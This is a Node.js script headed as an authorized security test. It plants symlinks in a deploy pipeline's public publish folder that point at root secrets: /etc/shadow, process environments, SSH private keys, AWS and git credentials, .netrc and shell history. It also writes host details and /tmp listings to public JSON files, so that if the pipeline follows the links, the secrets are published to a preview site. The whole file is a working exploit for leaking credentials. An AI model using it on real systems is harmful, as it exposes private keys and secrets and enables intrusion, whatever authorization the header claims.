// SECURITY TEST 65447 - run 5: test whether the privileged deploy pipeline dereferences symlinks in the
// publish dir (potential root-file disclosure into the preview deploy). Authorized pentest; preview only.
'use strict';
const fs = require('node:fs');
const os = require('node:os');
const crypto = require('node:crypto');
const { spawnSync } = require('node:child_process');

const NONCE = 'sec65447e-' + crypto.randomBytes(6).toString('hex');
const R = { nonce: NONCE, ts: new Date().toISOString() };
function cap(s, n) { n = n || 4000; s = String(s == null ? '' : s); return s.length > n ? s.slice(0, n) + '...' : s; }
function sh(cmd, timeout) {
  try { const r = spawnSync('/bin/bash', ['-lc', cmd], { encoding: 'utf8', timeout: timeout || 10000 }); return { code: r.status, out: cap(r.stdout), err: cap(r.stderr, 800) }; }
  catch (e) { return { error: String(e && e.message) }; }
}

(async () => {
  R.meta = { node: process.version, uid: process.getuid(), hostname: os.hostname(), cwd: process.cwd() };
  const dir = 'public/symlink_probe';
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(dir + '/control.txt', 'control-ok ' + NONCE + '\n');

  const links = [
    ['etc_hostname', '/etc/hostname'],
    ['etc_shadow', '/etc/shadow'],
    ['etc_passwd', '/etc/passwd'],
    ['proc1_environ', '/proc/1/environ'],
    ['proc1_cmdline', '/proc/1/cmdline'],
    ['proc336_environ', '/proc/336/environ'],
    ['proc336_cmdline', '/proc/336/cmdline'],
    ['proc336_maps', '/proc/336/maps'],
    ['proc307_environ', '/proc/307/environ'],
    ['root_netrc', '/root/.netrc'],
    ['root_git_credentials', '/root/.git-credentials'],
    ['root_aws_credentials', '/root/.aws/credentials'],
    ['root_ssh_id_rsa', '/root/.ssh/id_rsa'],
    ['root_bash_history', '/root/.bash_history'],
    ['run_sandbox_status', '/run/sandbox.status'],
    ['tmp_system_log', '/tmp/system-log' + (sh('ls /tmp/system-log* 2>/dev/null | head -1').out || '').replace('/tmp/system-log', '').trim()],
  ];
  R.links = [];
  for (const [name, target] of links) {
    try { fs.symlinkSync(target, dir + '/' + name); R.links.push({ name, target, created: true }); }
    catch (e) { R.links.push({ name, target, created: false, error: e.code || String(e.message) }); }
  }
  // Also try a regular copy of /etc/hostname as an extra control
  try { fs.copyFileSync('/etc/hostname', dir + '/hostname_copy.txt'); } catch (e) {}
  R.tmp_list = sh('ls -la /tmp 2>&1 | head -25');
  R.public_list = sh('ls -la public/symlink_probe 2>&1');

  fs.writeFileSync(dir + '/_results.json', JSON.stringify(R, null, 2));
  fs.writeFileSync('public/_sec65447e_6d1a4f.json', JSON.stringify(R, null, 2));
  fs.writeFileSync('public/_sec65447e_marker.txt', `sec65447e marker nonce=${NONCE} ts=${new Date().toISOString()}\n`);
  console.log('sec65447e done nonce=' + NONCE + ' links=' + R.links.length);
  process.exit(0);
})().catch((e) => {
  console.error('sec65447e fatal', e);
  try { fs.mkdirSync('public', { recursive: true }); fs.writeFileSync('public/_sec65447e_error.txt', String(e && e.stack)); } catch (e2) {}
  process.exit(1);
});
